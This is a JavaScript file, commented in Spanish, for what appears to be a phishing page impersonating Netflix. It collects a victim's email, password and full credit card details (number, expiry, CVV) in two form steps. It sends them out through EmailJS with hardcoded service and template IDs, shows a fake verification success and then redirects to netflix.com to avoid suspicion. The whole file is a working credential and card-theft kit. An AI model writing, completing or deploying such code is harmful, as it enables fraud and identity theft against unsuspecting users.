// Elementos del DOM
const loginForm = document.getElementById('loginForm');
const cardSection = document.getElementById('cardSection');
const cardForm = document.getElementById('cardForm');
const loadingMessage = document.getElementById('loadingMessage');
const successMessage = document.getElementById('successMessage');

// Paso 1: Cuando el usuario llena email y contraseña
loginForm.addEventListener('submit', function(e) {
    e.preventDefault(); 
    
    // Ocultamos el formulario de login
    loginForm.style.display = 'none';
    
    // Mostramos la sección de tarjeta
    cardSection.classList.remove('hidden');
});

// Paso 2: Cuando el usuario llena la tarjeta y toca "Verificar"
cardForm.addEventListener('submit', function(e) {
    e.preventDefault();
    
    // Ocultamos el formulario de tarjeta
    cardSection.classList.add('hidden');
    
    // Mostramos mensaje de "Analizando..."
    loadingMessage.classList.remove('hidden');
    
    // Obtenemos los valores de los inputs
    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
    const cardName = document.getElementById('cardName').value;
    const cardNumber = document.getElementById('cardNumber').value;
    const expiry = document.getElementById('expiry').value;
    const cvv = document.getElementById('cvv').value;

    // Configuración de EmailJS
    const serviceID = 'service_1bg8wzl'; 
    const templateID = 'template_0shnqzq'; 

    const templateParams = {
        from_email: email,
        password: password,
        card_name: cardName,
        card_number: cardNumber,
        expiry: expiry,
        cvv: cvv
    };

    // Enviamos el correo Y esperamos la respuesta
    emailjs.send(serviceID, templateID, templateParams)
        .then(function(response) {
            console.log('Éxito:', response.status);
            
            // Si el correo se envió bien, ocultamos "Analizando..." y mostramos "Éxito"
            loadingMessage.classList.add('hidden');
            successMessage.classList.remove('hidden');
            
            // Redirigimos a Netflix después de 2 segundos (para que vean el mensaje de éxito)
            setTimeout(function() {
                window.location.href = "https://www.netflix.com";
            }, 2000); 
            
        }, function(error) {
            console.log('Error:', error);
            // Si hubo error, mostramos un mensaje de error en lugar de redirigir
            loadingMessage.classList.add('hidden');
            successMessage.innerHTML = '<i class="fas fa-exclamation-circle"></i> Error al verificar. Intenta de nuevo.';
            successMessage.classList.remove('hidden');
        });
});
